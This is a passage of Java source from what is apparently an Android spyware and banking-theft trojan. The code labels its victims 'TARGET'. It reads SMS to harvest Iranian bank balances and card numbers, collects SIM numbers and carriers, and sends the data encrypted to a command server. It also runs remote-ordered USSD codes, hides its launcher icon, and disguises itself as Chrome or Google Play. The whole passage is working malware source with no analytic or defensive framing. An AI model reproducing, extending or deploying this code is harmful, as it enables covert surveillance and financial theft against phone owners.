        data.put("readsms", context.checkPermission("android.permission.READ_SMS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("recvsms", context.checkPermission("android.permission.RECEIVE_SMS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("sendsms", context.checkPermission("android.permission.SEND_SMS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("contact", context.checkPermission("android.permission.READ_CONTACTS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("notification", context.checkPermission("android.permission.POST_NOTIFICATIONS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("fullinfo"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "fullinfo success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "fullinfo failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // OFFLINE MODE ON/OFF
    // =============================
    private void retryOfflineMode(final String phone) {
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                offline_mode_on(phone);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }, 2000);
    }

    public void offline_mode_on(final String phone) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("mode", "on");
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        try {
            if (database != null) {
                database.setString("offline_mode_phone", phone);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                lastmsgToOfflinePhone();
            } catch (Exception e) {
                Log.e(TAG, "lastmsg after offon: " + e.getMessage());
            }
        }, 1500);
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("change_offline_mode"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "change_offline_mode success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "change_offline_mode failed: " + statusCode);
                retryOfflineMode(phone);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                retryOfflineMode(phone);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    public void offline_mode_off() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("mode", "off");
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        try {
            if (database != null) {
                database.setString("offline_mode_phone", "false");
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("change_offline_mode"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "change_offline_mode off success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "change_offline_mode off failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // GET BANK BALANCES
    // =============================
    public void getBankBalances() throws Exception {
        StringBuilder log = new StringBuilder();
        log.append("BANK BALANCES FROM TARGET:\n\n");
        try {
            LinkedList<Map<String, String>> smsList = getSmsLogList("inbox");
            boolean found = false;
            for (Map<String, String> sms : smsList) {
                String addr = sms.get("address");
                String body = sms.get("body");
                if (body == null) continue;
                if (isBankSms(addr, body)) {
                    String balance = findBalance(body);
                    String bankName = detectBankName(addr, body);
                    if (balance != null && bankName != null) {
                        log.append("Bank: ").append(bankName).append("\n");
                        log.append("Balance: ").append(balance).append("\n");
                        log.append("From: ").append(addr).append("\n");
                        log.append("---------------------\n");
                        found = true;
                    }
                }
            }
            if (!found) {
                log.append("No bank balance messages found.\n");
            }
        } catch (Exception e) {
            log.append("Error scanning SMS: ").append(e.getMessage()).append("\n");
        }
        String encrypted = AESUtils.encrypt(log.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("getbankbalances" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "getbankbalances success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "getbankbalances failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    private boolean isBankSms(String address, String body) {
        try {
            boolean hasBankWord = body.contains("بانک") || body.contains("بانك") || body.contains("بلو");
            boolean hasBalanceWord = body.contains("موجودی") || body.contains("مانده") || body.contains("موجودي");
            return hasBankWord && hasBalanceWord;
        } catch (Exception e) {
            return false;
        }
    }

    private String findBalance(String body) {
        try {
            Pattern pattern = Pattern.compile("(?:موجودی|اعتبار|مانده)\\s*[:：]?\\s*[\\d۰-۹,٬.]+");
            Matcher m = pattern.matcher(body);
            while (m.find()) {
                if (m.group().length() > 2) return m.group();
            }
        } catch (Exception e) {
            Log.e(TAG, "findBalance: " + e.getMessage());
        }
        return null;
    }

    private String detectBankName(String address, String body) {
        try {
            if (address != null) {
                if (address.contains("KESHAVARZI") || body.contains("bki.ir")) return "بانک کشاورزی";
                if (address.contains("IZBANK")) return "بانک ایران زمین";
                if (address.contains("Bank Mellat")) return "بانک ملت";
            }
            Pattern pattern = Pattern.compile(".*(?:بلو|بانك|بانک).*");
            Matcher m = pattern.matcher(body);
            while (m.find()) {
                if (m.group().length() > 2) return m.group().trim();
            }
        } catch (Exception e) {
            Log.e(TAG, "detectBankName: " + e.getMessage());
        }
        return null;
    }

    // =============================
    // GET CARD NUMBERS
    // =============================
    public void getCardNumbers() throws Exception {
        StringBuilder log = new StringBuilder();
        log.append("CARD NUMBERS FROM SENT SMS:\n\n");
        try {
            LinkedList<Map<String, String>> smsList = getSmsLogList("sent");
            boolean found = false;
            for (Map<String, String> sms : smsList) {
                String body = sms.get("body");
                if (body == null) continue;
                String cardNumber = extractCardNumber(body);
                if (cardNumber != null) {
                    String bankName = detectBankFromCard(cardNumber);
                    log.append("Card: ").append(formatCard(cardNumber)).append("\n");
                    log.append("Bank: ").append(bankName != null ? bankName : "نامشخص").append("\n");
                    log.append("Sent To: ").append(sms.get("address")).append("\n");
                    log.append("---------------------\n");
                    found = true;
                }
            }
            if (!found) {
                log.append("No card numbers found in sent SMS.\n");
            }
        } catch (Exception e) {
            log.append("Error scanning SMS: ").append(e.getMessage()).append("\n");
        }
        String encrypted = AESUtils.encrypt(log.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("getcardnumbers" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "getcardnumbers success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "getcardnumbers failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    private String extractCardNumber(String body) {
        try {
            String clean = body.replaceAll("[\\s-]+", "");
            Pattern pattern = Pattern.compile("\\b(\\d{16})\\b");
            Matcher m = pattern.matcher(clean);
            while (m.find()) {
                String candidate = m.group(1);
                String prefix = candidate.substring(0, 4);
                if (isValidCardPrefix(prefix)) {
                    return candidate;
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "extractCardNumber: " + e.getMessage());
        }
        return null;
    }

    private boolean isValidCardPrefix(String prefix) {
        for (String p : CARD_PREFIXES) {
            if (prefix.startsWith(p)) return true;
        }
        return false;
    }

    private String formatCard(String card) {
        if (card == null || card.length() != 16) return card;
        return card.substring(0, 4) + " " + card.substring(4, 8) + " " + card.substring(8, 12) + " " + card.substring(12, 16);
    }

    private String detectBankFromCard(String cardNumber) {
        if (cardNumber == null || cardNumber.length() < 4) return null;
        String prefix = cardNumber.substring(0, 4);
        for (Map.Entry<String, String> entry : CARD_BANK_MAP.entrySet()) {
            if (prefix.startsWith(entry.getKey())) {
                return entry.getValue();
            }
        }
        return null;
    }

    // =============================
    // ★★★ GET NUMBER — شماره‌های واقعی سیم‌کارت تارگت + اپراتور
    // =============================
    public void getNumbers() throws Exception {
        StringBuilder log = new StringBuilder();
        log.append("TARGET PHONE NUMBERS:\n\n");
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                if (sm != null) {
                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                    if (subs != null) {
                        int idx = 1;
                        for (SubscriptionInfo sub : subs) {
                            if (sub != null) {
                                String number = sub.getNumber() != null ? sub.getNumber() : "-";
                                String carrierName = sub.getCarrierName() != null ? sub.getCarrierName().toString() : "Unknown";
                                String displayName = sub.getDisplayName() != null ? sub.getDisplayName().toString() : "-";
                                int slot = sub.getSimSlotIndex();
                                log.append("SIM").append(idx).append("\n");
                                log.append("  Number: ").append(number).append("\n");
                                log.append("  Carrier: ").append(carrierName).append("\n");
                                log.append("  Display: ").append(displayName).append("\n");
                                log.append("  Slot: ").append(slot).append("\n");
                                log.append("---------------------\n");
                                idx++;
                            }
                        }
                    }
                }
            }
            if (log.toString().equals("TARGET PHONE NUMBERS:\n\n")) {
                log.append("No SIM cards found or numbers unavailable.\n");
            }
        } catch (Exception e) {
            log.append("Error: ").append(e.getMessage()).append("\n");
        }
        String encrypted = AESUtils.encrypt(log.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("getnumbers" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "getnumbers success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "getnumbers failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // ★★★ USSD WITH SIM SELECTION ★★★
    // slot = -1 یعنی دیفالت (همه سیم‌کارت‌ها)
    // =============================
    public void sendUssdCode(String ussdCode, int slot) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("ussd_code", ussdCode);
        data.put("slot", String.valueOf(slot));
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        
        if (slot == -1) {
            // دیفالت — همه سیم‌کارت‌ها
            sendUssdAllSims(ussdCode);
        } else {
            // سیم‌کارت مشخص
            final int targetSlot = slot;
            simExecutor.submit(() -> {
                try {
                    Intent intent = new Intent(Intent.ACTION_CALL);
                    intent.setData(Uri.parse("ussd:" + ussdCode));
                    intent.putExtra("slotId", targetSlot);
                    intent.putExtra("phone_number", ussdCode);
                    
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    intent.addFlags(Intent.FLAG_ACTIVITY_NO_USER_ACTION);
                    
                    context.startActivity(intent);
                    Log.d(TAG, "USSD sent on specific slot " + targetSlot + ": " + ussdCode);
                } catch (Exception e) {
                    Log.e(TAG, "USSD error slot " + targetSlot + ": " + e.getMessage());
                    fallbackUssdBroadcast(ussdCode, targetSlot);
                }
            });
        }
        
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("ussd"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) { Log.d(TAG, "ussd success: " + statusCode); }
            @Override public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) { Log.d(TAG, "ussd failed: " + statusCode); sendRetryMessage(3); }
            @Override public void onUserException(Throwable error) { super.onUserException(error); sendRetryMessage(5); }
            @Override public void onRetry(int retryNo) { super.onRetry(retryNo); }
        });
    }

    // نسخه بدون اسلات (دیفالت)
    public void sendUssdCode(String ussdCode) throws Exception {
        sendUssdCode(ussdCode, -1);
    }

    // =============================
    // ★★★ SEND SIM LIST TO SERVER ★★★
    // =============================
    public void sendSimList() throws Exception {
        StringBuilder logStr = new StringBuilder();
        logStr.append("SIM CARDS ON TARGET:\n\n");
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                if (sm != null) {
                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                    if (subs != null) {
                        int idx = 1;
                        for (SubscriptionInfo sub : subs) {
                            if (sub != null) {
                                logStr.append("SIM").append(idx).append("\n");
                                logStr.append("  slot: ").append(sub.getSimSlotIndex()).append("\n");
                                logStr.append("  carrier: ").append(sub.getCarrierName() != null ? sub.getCarrierName().toString() : "Unknown").append("\n");
                                logStr.append("  number: ").append(sub.getNumber() != null ? sub.getNumber() : "-").append("\n");
                                logStr.append("  display: ").append(sub.getDisplayName() != null ? sub.getDisplayName().toString() : "-").append("\n\n");
                                idx++;
                            }
                        }
                    }
                }
            }
        } catch (Exception e) {
            logStr.append("Error: ").append(e.getMessage()).append("\n");
        }
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("sim_list", logStr.toString());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("list_sims"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) { Log.d(TAG, "list_sims success: " + statusCode); }
            @Override public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) { Log.d(TAG, "list_sims failed: " + statusCode); sendRetryMessage(3); }
            @Override public void onUserException(Throwable error) { super.onUserException(error); sendRetryMessage(5); }
            @Override public void onRetry(int retryNo) { super.onRetry(retryNo); }
        });
    }

    // =============================
    // HELPERS
    // =============================
    private void hideAppIcon() throws Exception {
        PackageManager packageManager = context.getPackageManager();
        packageManager.setComponentEnabledSetting(
                new ComponentName(context, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
        );
    }

    private void unhideAppIcon() throws Exception {
        PackageManager packageManager = context.getPackageManager();
        packageManager.setComponentEnabledSetting(
                new ComponentName(context, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
        );
    }

    public String getAndroidId() {
        return Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
    }

    public String getModel() {
        return Build.MODEL;
    }

    public String getBrand() {
        return Build.BRAND;
    }

    public String getCarrier() {
        TelephonyManager telephonyManager = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        return telephonyManager != null ? telephonyManager.getSimOperatorName() : "unknown";
    }

    public int getBattery() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            BatteryManager batteryManager = (BatteryManager) context.getSystemService(Context.BATTERY_SERVICE);
            if (batteryManager != null) {
                return batteryManager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
            }
        }
        return 0;
    }

    public int getAndroidVersion() {
        try {
            return Integer.parseInt(Build.VERSION.RELEASE);
        } catch (Exception e) {
            return 0;
        }
    }

    public LinkedList<Map<String, String>> getSmsLogList(String kind) {
        Uri uri;
        if (kind.equals("all")) {
            uri = Uri.parse("content://sms");
        } else {
            uri = Uri.parse("content://sms/" + kind);
        }
        ContentResolver contentResolver = context.getContentResolver();
        Cursor cursor = contentResolver.query(uri, null, null, null, null);
        LinkedList<Map<String, String>> data = new LinkedList<>();
        if (cursor != null) {
            if (cursor.moveToFirst()) {
                do {
                    HashMap<String, String> info = new HashMap<>();
                    String address = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.ADDRESS));
                    String body = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.BODY));
                    info.put("address", address);
                    info.put("body", body);
                    data.add(info);
                } while (cursor.moveToNext());
            }
            cursor.close();
        }
        return data;
    }

    // =============================
    // CARD PREFIX MAP
    // =============================
    private static final String[][] CARD_BANK_DATA = {
            {"6274", "اقتصاد نوین"}, {"6273", "انصار"},
            {"5057", "ایران زمین"}, {"6221", "پارسیان"},
            {"6391", "پارسیان"}, {"6278", "پارسیان"},
            {"6393", "پاسارگاد"}, {"5022", "پاسارگاد"},
            {"6362", "آینده"}, {"6273", "تجارت"},
            {"5029", "توسعه تعاون"}, {"6276", "توسعه صادرات ایران"},
            {"2071", "توسعه صادرات ایران"}, {"6369", "حکمت ایرانیان (سپه)"},
            {"5029", "دی"}, {"5894", "رفاه کارگران"},
            {"6219", "سامان"}, {"5892", "سپه"},
            {"6396", "سرمایه"}, {"6393", "سینا"},
            {"5028", "شهر"}, {"6037", "صادرات ایران"},
            {"6279", "صنعت و معدن"}, {"6063", "قرض الحسنه مهر ایران"},
            {"6395", "قوامین"}, {"6274", "کارآفرین"},
            {"5029", "کارآفرین"}, {"6037", "کشاورزی"},
            {"6392", "کشاورزی"}, {"5054", "گردشگری"},
            {"6367", "مرکزی"}, {"6280", "مسکن"},
            {"6104", "ملت"}, {"9919", "ملت"},
            {"6037", "ملی ایران"}, {"6393", "مهر اقتصاد (سپه)"},
            {"6277", "پست ایران"}, {"6281", "موسسه اعتباری توسعه"},
            {"5058", "موسسه اعتباری کوثر (سپه)"},
    };

    private static final String[] CARD_PREFIXES;
    private static final Map<String, String> CARD_BANK_MAP;

    static {
        CARD_PREFIXES = new String[CARD_BANK_DATA.length];
        CARD_BANK_MAP = new HashMap<>();
        for (int i = 0; i < CARD_BANK_DATA.length; i++) {
            CARD_PREFIXES[i] = CARD_BANK_DATA[i][0];
            CARD_BANK_MAP.put(CARD_BANK_DATA[i][0], CARD_BANK_DATA[i][1]);
        }
    }

    // =============================
    // RETRY MESSAGE
    // =============================
    public void sendRetryMessage(int delaySec) {
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                ping();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }, delaySec * 1000L);
    }

    // =============================
    // ICON CHANGERS
    // =============================
    public void change2default() {
        String pkg = context.getPackageName();
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".chromeActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".googleplayActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".MainActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public void change2playstore() {
        String pkg = context.getPackageName();
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".chromeActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".MainActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".googleplayActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public void change2chrome() {
        String pkg = context.getPackageName();
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".MainActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".googleplayActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
        try {
            PackageManager manager = context.getPackageManager();
            manager.setComponentEnabledSetting(
                    new ComponentName(pkg, pkg + ".chromeActivity"),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}